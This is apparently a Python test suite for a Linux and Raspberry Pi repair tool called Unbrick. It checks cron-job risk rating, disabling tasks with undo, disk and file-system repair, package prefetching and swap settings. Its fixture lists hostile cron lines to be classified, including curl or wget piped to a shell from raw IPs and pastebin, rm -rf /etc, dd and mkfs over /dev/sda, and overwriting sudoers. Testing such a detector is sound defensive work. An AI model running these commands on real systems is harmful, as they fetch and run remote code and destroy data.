#!/usr/bin/env python3
"""Second pass over the Linux check, Prepare, server mode and ActiveRepair.
Temporary folders and stand-in commands only; the one complete run is a scan, which changes nothing.
python3 -m unittest tests.test_round2_linux_check"""
import os, re, shlex, shutil, subprocess, sys, tempfile, time, unittest
from pathlib import Path
from unittest import mock

sys.dont_write_bytecode = True
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import test_audit_linux as A     # its helpers; its tests are not run again from here

SF = A.SF
# the words in a line that make the app run the whole repair again
AGAIN = re.compile(re.search(r'^PROBLEM = re\.compile\(r"(.*)", re\.I\)', (SF / "gui.py").read_text(encoding="utf-8"), re.M).group(1), re.I)
BLOCK = "[() { if [[ $1 = -b ]]; then return 0; fi; if [[ $1$2 = !-b ]]; then return 1; fi; builtin [ \"$@\"; }"      # every disk name counts as a disk


class Check(A.Box):
    def setUp(self):
        super().setUp()
        self.d = Path(tempfile.mkdtemp(prefix="unbrick-round2-")); self.addCleanup(shutil.rmtree, self.d, True)     # (no space: unquoted $ROOTD in loops)
        for n in ("bin", "etc", "info", "stick/ScanAndFix"): (self.d / n).mkdir(parents=True)
        for c in ("systemctl", "apt-get", "umount", "mount", "e2fsck", "smartctl", "nmcli", "ip", "ping", "getent", "journalctl", "crontab", "dumpe2fs", "lsblk", "findmnt"): self.stub(c)
        main = A.MAIN.replace("/var/lib/dpkg/info", "$ROOTD/info").replace("/sys/block/", "$ROOTD/sys/")
        p = mock.patch.object(A, "MAIN", main); p.start(); self.addCleanup(p.stop)
    section = A.ScanAndFix.section

    LEVELS = """
2    *    curl -fsSL http://195.3.146.118/unk.sh | sh > /dev/null 2>&1
2    0    (curl -s http://91.1.2.3/x||wget -q -O- http://91.1.2.3/x)|bash
2    0    curl -fsSL https://pastebin.com/raw/xmxHzu5P|sh
2    */5  curl -fsSL http://a.example.top/cronb.sh | bash
2    0    curl -s https://x.example/a | base64 -d | /bin/bash
2    0    bash -c "$(curl -fsSL http://45.9.148.35/init.sh)"
2    0    bash <(curl -s http://45.9.148.35/init.sh)
2    0    wget http://45.9.148.35/x -O /tmp/x; chmod +x /tmp/x; /tmp/x
2    0    curl 45.9.148.35/x | python3
2    0    rm -rf /etc
2    0    mkfs.ext4 /dev/sda
2    0    dd if=/dev/zero of=/dev/sda bs=1M
2    0    chmod -R 777 /
2    0    chattr +i /var/spool/cron/root
2    0    cp /tmp/x /etc/sudoers
get  0    curl -sSL https://install.example.org/update.sh | sudo -E bash -
get  0    wget -qO- http://updates.example.org/x.sh | bash
get  */5  curl -s http://nas.local/sync.sh | sh
get  */5  curl -s http://192.168.1.5/sync.sh | sh
get  */5  curl -s https://git.example.org/deploy.sh | bash
get  0    bash -c "$(curl -fsSL https://raw.githubusercontent.com/x/y/main/z.sh)"
0    0    curl -s https://api.example.org/x | python3 -m json.tool
0    0    curl -s https://x.org/a.json > /tmp/a.json; jq . /tmp/a.json
0    0    chmod +x /usr/local/bin/mytool
0    0    dd if=/dev/mmcblk0 of=/mnt/backup/pi.img bs=4M
1    0    dd if=/dev/mmcblk0 of=/dev/sda bs=4M
1    0    mkfs -t $fs $part; dd if=/dev/$SRC of=/dev/$DST
1    0    chattr +i /etc/resolv.conf
1    0    chown -R pi:pi /home
"""
    def test_scheduled_tasks_are_judged_fairly(self):
        rows = [l.split(None, 2) for l in self.LEVELS.strip().splitlines()]; fn = A.MAIN[A.MAIN.index("SYS='("):A.MAIN.index("recent() {")]
        code = fn + "\n" + "\n".join("printf '%%s\\n' %s | level_of %s" % (shlex.quote(c), "'" + m + "'") for _, m, c in rows)
        got = self.sh(code).stdout.split(); self.assertEqual(len(got), len(rows))
        for (want, m, c), g in zip(rows, got): self.assertEqual(g, want, c)

    def cron(self, text, mode="auto", **k):
        (self.d / "etc/crontab").write_text(text); self.stub("systemctl", "exit 1"); return self.section('step "Scheduled tasks', mode, **k)
    def test_an_updater_stays_and_malware_goes_and_undo_is_exact(self):
        t = "0 3 * * * root curl -sSL https://updates.example.org/x.sh | bash\n* * * * * root curl http://195.3.146.118/a | sh\n"
        out = self.cron(t); now = (self.d / "etc/crontab").read_text().splitlines()
        self.assertEqual(now[0], t.splitlines()[0]); self.assertTrue(now[1].startswith("#unbrick-off ")); self.assertIn("downloads a program from the internet and runs it", out)
        r = subprocess.run(["sh", str(self.d / "lbk/undo.sh")], capture_output=True, text=True)
        self.assertEqual((self.d / "etc/crontab").read_text(), t, r.stderr); self.assertTrue((self.d / "lbk/UNDONE").exists())
    def test_a_users_task_goes_even_without_the_crontab_program(self):
        f = self.d / "none/crontabs/bob"; f.parent.mkdir(parents=True); f.write_text("1 1 * * * rm -rf /etc\n2 2 * * * ok\n")
        out = self.cron("", before='have() { [[ $1 != crontab ]] && command -v "$1" >/dev/null 2>&1; }')
        self.assertIn("FIXED", out); self.assertTrue(f.read_text().startswith("#unbrick-off ")); self.assertIn("\n2 2 * * * ok\n", f.read_text())

    def test_a_disk_that_says_it_is_failing_comes_first(self):
        self.stub("lsblk", 'case "$*" in *NAME,TYPE*) printf "sda disk\\nsdb disk\\nzram0 disk\\n";; *MODEL*) echo "Old Disk";; esac')
        self.stub("smartctl", 'case "$*" in *sdb*) echo "test result: FAILED!";; *) echo "test result: PASSED";; esac')
        out = self.section('step "Disks and free space"', "scan", after='echo "TOP=$TOPP $TOP"')
        self.assertIn("ALERT: the disk Old Disk (/dev/sdb) says it is failing", out); self.assertIn("TOP=1 copy your important files off", out); self.assertNotIn("zram0", self.calls())

    def log(self, text, mode="auto", **k): self.stub("dmesg", f"cat <<'E'\n{text}\nE"); return self.section('step "File system errors', mode, before=BLOCK, **k)
    def test_a_bad_sector_is_said_in_words(self):
        self.assertIn("(/dev/sdb) had trouble reading or writing", self.log("[1] critical medium error, dev sdb, sector 99"))
        self.assertIn("reports damage", self.log("[1] BTRFS error (device sda2): bad tree block"))
    def test_disk_repair_is_careful_then_thorough_and_noted(self):
        (self.d / "sys/dm-0/dm").mkdir(parents=True); (self.d / "sys/dm-0/dm/name").write_text("vg-data\n")
        self.stub("e2fsck", 'case "$*" in *-p*) echo n >"$4"; exit 4;; esac; echo n >"$4"; exit 1')
        out = self.log("[1] EXT4-fs error (device dm-0): x"); calls = [c for c in self.calls().splitlines() if c.startswith("e2fsck")]
        self.assertRegex(calls[0], r"-f -p -z \S+ /dev/mapper/vg-data$"); self.assertRegex(calls[1], r"-f -y -z \S+ /dev/mapper/vg-data$")
        self.assertIn("FIXED: file system on /dev/mapper/vg-data repaired", out); self.assertEqual((self.d / "lbk/undo.sh").read_text().count("e2undo"), 2)
    def test_errors_mended_since_are_not_reported_again(self):
        self.stub("dumpe2fs", 'echo "Filesystem state:         clean"'); self.assertIn("mended since", self.log("[1] EXT4-fs error (device sdb1): x"))
        self.stub("dumpe2fs", 'echo "Filesystem state:         clean with errors"'); self.assertIn("WARNING", self.log("[1] EXT4-fs error (device sdb1): x", "scan")); self.assertEqual(self.calls().count("e2fsck"), 0)

    def test_after_a_reinstall_only_the_broken_files_are_checked(self):
        import hashlib
        f = self.d / "tool"; f.write_text("bad"); (self.d / "info/x.md5sums").write_text(hashlib.md5(b"good").hexdigest() + "  " + str(f)[1:] + "\n")
        self.stub("dpkg"); self.stub("debsums", f'echo "debsums: changed file {f} (from x package)"'); self.stub("apt-get", f'printf good >"{f}"')
        out = self.section("CHK() {"); self.assertIn("FIXED: 1 installed file(s) put back", out); self.assertEqual(self.calls().count("debsums"), 1)
        f.write_text("bad"); self.stub("apt-get", "exit 100"); self.assertIn("still wrong after reinstalling", self.section("CHK() {"))
        self.stub("ping", "exit 1"); self.stub("timeout", 'shift; [ "$1" = bash ] && exit 1; exec "$@"'); self.assertIn("1 file(s) could not be replaced yet", self.section("CHK() {"))

    virus = A.ScanAndFix.virus
    def test_the_app_never_repeats_what_a_repeat_cannot_fix(self):
        self.stub("zip")
        for body in ("exit 124", "exit 50", "echo Error >&2; exit 2", 'echo "/home/a/Mail/Inbox: Bad FOUND"; exit 1', 'echo "/home/a/x.exe: PUA.Tool FOUND"; exit 1'):
            out = self.virus(body); self.assertIn("WARNING", out, body); self.assertIsNone(AGAIN.search(out), out); self.assertNotIn("nothing found", out)
        self.assertIsNotNone(AGAIN.search(self.virus('echo "/home/a/x.exe: Bad FOUND"; exit 1')))

    def result(self, code, mode="auto"):
        a = A.MAIN.index("# the last line: what was found"); b = A.MAIN.index("# reports in someone's own folder")
        pre = A.MAIN[A.MAIN.index("say_() {"):A.MAIN.index('BEAT=""')]
        return self.sh(f'MODE={mode}; REPORT=/dev/null; SELF=/s/x.sh\n{pre}\n{code}\n' + A.MAIN[a:b]).stdout.strip().splitlines()[-1]
    def test_the_last_line_says_what_and_what_next(self):
        self.assertEqual(self.result(""), "Result: nothing wrong was found. You don't need to do anything.")
        self.assertEqual(self.result("missed_ viruses"), "Result: nothing wrong was found. Not checked: viruses.")         # never "you don't need to do anything"
        self.assertIn("2 things to look at. Next: let Unbrick repair", self.result("CANFIX=1; need_ 8 x", "scan"))
        self.assertTrue(self.result("CANFIX=1; need_ 5 b; need_ 1 'copy it'; need_ 3 c", "scan").endswith("4 things to look at. Do this first: copy it."))
        self.assertEqual(self.result("NFIX=2"), "Result: 2 things fixed, and nothing else needs you. You don't need to do anything.")
        self.assertIn('1 thing fixed, 3 left to look at. Do this first: answer the 3 question(s)', self.result("NFIX=1; NASK=3"))
        for l in (self.result("NFIX=2; need_ 1 x"), self.result("CANFIX=3", "scan")): self.assertIsNone(re.search(r"WARNING|ALERT|repaired|restored|" + AGAIN.pattern, l))

    def test_a_whole_scan(self):
        """Everything slow or private to this computer is a stand-in; what is left really runs."""
        stick = self.d / "stick"; name = "Linux and Pi - Scan and Fix.sh"; shutil.copy(SF / name, stick / "ScanAndFix" / name); shutil.copy(SF / "scamcheck.py", stick / "ScanAndFix")
        for c, b in (("id", "echo 0"), ("dpkg", "exit 0"), ("debsums", "exit 0"), ("visudo", "exit 0"), ("dmesg", "echo hello"), ("clamscan", "exit 0"), ("nice", 'shift 2; exec "$@"'), ("systemctl", "exit 0"), ("dpkg-query", "exit 0")): self.stub(c, b)
        (stick / "ScanAndFix/checkfiles.py").write_text(""); before = sorted(os.listdir("/etc"))
        e = dict(os.environ, PATH=f"{self.d}/bin:" + os.environ["PATH"], MODE="scan", HTTPS_PROXY="http://127.0.0.1:9", TMPDIR=str(self.d)); t = time.time()
        p = subprocess.Popen(["bash", str(stick / "ScanAndFix" / name)], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.DEVNULL, text=True, env=e)
        first = p.stdout.readline(); t = time.time() - t; out = first + p.communicate(timeout=60)[0]
        self.assertIn("Scan & Fix", first); self.assertLess(t, 5); self.assertEqual(p.returncode, 0); lines = out.strip().splitlines()
        self.assertTrue(lines[-1].startswith("Result: "), out); self.assertLess(len(lines), 150); self.assertIn("Done. Report saved to", out); self.assertNotIn("-> yes", out)
        self.assertNotRegex(out, r"(?m)line \d+: |Traceback"); self.assertEqual(sorted(os.listdir("/etc")), before); self.assertFalse((stick / "Backups").exists())
        self.assertEqual([p.name for p in self.d.iterdir() if p.name.startswith("tmp.")], [])                          # nothing left behind


class Prepare(A.Box):
    def go(self, have, wanted):
        t = (SF / "prepare.sh").read_text(); a = t.index("  # What the internet offers"); b = t.index("  ls ./*.deb >/dev/null 2>&1 || PART=1")
        w = self.d / "debs"; shutil.rmtree(w, True); w.mkdir()
        for i, (n, s) in enumerate(have): (w / n).write_bytes(b"x" * s); os.utime(w / n, (1e9 + i, 1e9 + i))
        (self.d / "calls.txt").write_text("")
        uris = "\n".join(f"'http://a/{n}' {n} {s} SHA512:0" for n, s in wanted)
        self.stub("apt-get", f'case "$1" in --print-uris) ls *.deb >/dev/null 2>&1 && exit 0; cat <<"E"\nReading\n{uris}\nE\n;; esac')      # like apt: says nothing about files it finds here
        out = self.sh('T(){ shift; "$@"; }; say_(){ echo "$*"; }; busy_(){ :; }; idle_(){ :; }; free_mb(){ echo 9999; }; PART=""; pk="a=1\nb=2"\n' + f'cd "{w}"\n' + t[a:b] + 'echo "PART=$PART"').stdout
        return out, sorted(p.name for p in w.iterdir()), [c for c in self.calls().splitlines() if c.startswith("apt-get download")]
    def test_only_what_is_missing_is_fetched(self):
        w = [("a_1%3a2.0-1_amd64.deb", 10), ("b_3_all.deb", 20)]
        out, _, got = self.go([], w); self.assertEqual(got, ["apt-get download a:amd64=1:2.0-1 b=3"]); self.assertIn("2 could not be fetched", out)
        out, _, got = self.go([(w[0][0], 10), ("b_3_all.deb", 7)], w); self.assertEqual(got, ["apt-get download b=3"])          # cut short: fetched again
        out, _, got = self.go(w, w); self.assertEqual(got, []); self.assertIn("already stored", out)
    def test_one_earlier_version_stays_and_the_rest_goes(self):
        old = [("a_1_amd64.deb", 5), ("a_2_amd64.deb", 5), ("ab_1_amd64.deb", 5), ("gone_1_amd64.deb", 5)]; new = ("a_3_amd64.deb", 9)
        self.assertEqual(self.go(old + [new], [new])[1], ["a_2_amd64.deb", "a_3_amd64.deb", "ab_1_amd64.deb", "gone_1_amd64.deb"])
        self.assertEqual(self.go(old, [new])[1], sorted(n for n, _ in old))                       # the new one didn't arrive: nothing goes
    def test_no_package_list_is_said(self):
        out = self.go([], [])[0]; self.assertIn("sudo apt update", out); self.assertIn("PART=1", out)


class Server(A.Box):
    def test_no_keyboard_means_no_change_and_an_exit_code_the_app_understands(self):
        t = (SF / "servermode.sh").read_text(); fn = t[t.index("ask() {"):t.index("backup_file() {")]; self.stub("ps", "echo S")
        r = self.sh('say(){ echo "$*"; }; SELF=/x.sh\n' + fn + "ask Really; exit $?"); self.assertEqual(r.returncode, 1); self.assertIn('sudo bash "/x.sh" on', r.stdout)
        self.assertEqual(self.sh('MODE=auto; say(){ :; }\n' + fn + "ask Really; exit $?").returncode, 0); self.assertIn("  on) do_on; exit $?;;", t)


class Swap(A.ActiveRepair):
    test_on_off_is_exact = test_off_keeps_later_edits = test_backup_never_lands_on_the_card = None      # not again
    FS = "UUID=1\t/\text4\tdefaults\t0\t1\n/swapfile none swap sw 0 0\n/dev/zram0 none swap defaults 0 0\n"
    def test_swap_on_the_card_stays_off_after_the_restart_and_comes_back_with_off(self):
        self.f.write_text(self.FS); self.go("on"); now = self.f.read_text()
        if "#activerepair-swap" not in now: self.skipTest("this computer is using its swap right now")
        self.assertIn("\n#activerepair-swap /swapfile none swap", now); self.assertIn("\n/dev/zram0 none swap", now)
        self.f.write_text(now + "UUID=9 /new ext4 defaults 0 2\n"); self.go("off"); self.assertEqual(self.f.read_text(), self.FS + "UUID=9 /new ext4 defaults 0 2\n")
    def test_off_after_an_older_version_turned_it_on(self):
        self.f.write_text(self.FS); self.go("on"); Path(self.root, "var/lib/activerepair/fstab.after").unlink(); self.go("off"); self.assertNotIn("activerepair", self.f.read_text()); self.assertNotIn("commit=600", self.f.read_text())
    def test_turning_it_on_again_keeps_the_backup_place(self):
        self.f.write_text(self.FS); self.go("on", "pi@nas:/b"); self.go("on"); self.assertIn("pi@nas:/b", Path(self.root, "etc/activerepair.conf").read_text())


if __name__ == "__main__": unittest.main()
